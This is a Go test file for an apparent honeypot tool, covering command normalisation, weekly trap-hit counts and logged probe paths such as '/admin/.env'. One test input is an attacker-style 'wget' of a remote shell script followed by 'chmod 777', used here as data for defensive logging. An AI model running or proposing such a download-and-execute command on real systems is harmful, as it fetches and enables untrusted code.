package main

import (
	"strings"
	"testing"
	"time"
)

func testBrain(t *testing.T) *brain {
	t.Helper()
	return newBrain(config{DataDir: t.TempDir(), DashUser: "admin"})
}

func TestNormCmd(t *testing.T) {
	if got := normCmd("wget  http://1.2.3.4/x.sh;  chmod 777 x.sh"); got != "wget http://<ip>/x.sh; chmod 777 x.sh" {
		t.Fatalf("got %q", got)
	}
	if got := normCmd("echo 1234567"); got != "echo <n>" {
		t.Fatalf("got %q", got)
	}
	if got := normCmd(strings.Repeat("a", 300)); len(got) != 120 {
		t.Fatalf("len %d", len(got))
	}
}

func TestBumpCap(t *testing.T) {
	m := map[string]int{"a": 1, "b": 1}
	bumpCap(m, "c", 2)
	if _, ok := m["c"]; ok {
		t.Fatal("added a key past the cap")
	}
	bumpCap(m, "a", 2)
	if m["a"] != 2 {
		t.Fatalf("a = %d", m["a"])
	}
}

func TestWeekHit(t *testing.T) {
	w := newWeek(mustTime("2026-12-09T10:00:00Z"))
	w.hit("wp", "1.1.1.1", 0)
	w.hit("wp", "1.1.1.1", 0)
	w.hit("wp", "2.2.2.2", 3)
	tw := w.Traps["wp"]
	if tw.Hits != 3 || len(tw.IPs) != 2 || tw.Seconds != 3 {
		t.Fatalf("got %+v", tw)
	}
	if w.ID != "2026-W50" {
		t.Fatalf("id %s", w.ID)
	}
}

func TestMissPath(t *testing.T) {
	w := newWeek(mustTime("2026-12-09T10:00:00Z"))
	w.miss("path", "/admin/.env?x=1")
	if w.Misses["/admin/.env"] != 1 {
		t.Fatalf("got %v", w.Misses)
	}
	w.miss("path", "/"+strings.Repeat("x", 199))
	for k := range w.Misses {
		if len(k) > 120 {
			t.Fatalf("path not cut: %d", len(k))
		}
	}
}

func TestWeekSaveLoad(t *testing.T) {
	dir := t.TempDir()
	b := newBrain(config{DataDir: dir})
	b.wk.hit("es", "3.3.3.3", 0)
	b.save()
	b2 := newBrain(config{DataDir: dir})
	if b2.wk.Traps["es"] == nil || b2.wk.Traps["es"].Hits != 1 || b2.wk.ID != b.wk.ID {
		t.Fatalf("not reloaded: %+v", b2.wk)
	}
}

func mustTime(s string) time.Time {
	t, err := time.Parse(time.RFC3339, s)
	if err != nil {
		panic(err)
	}
	return t
}
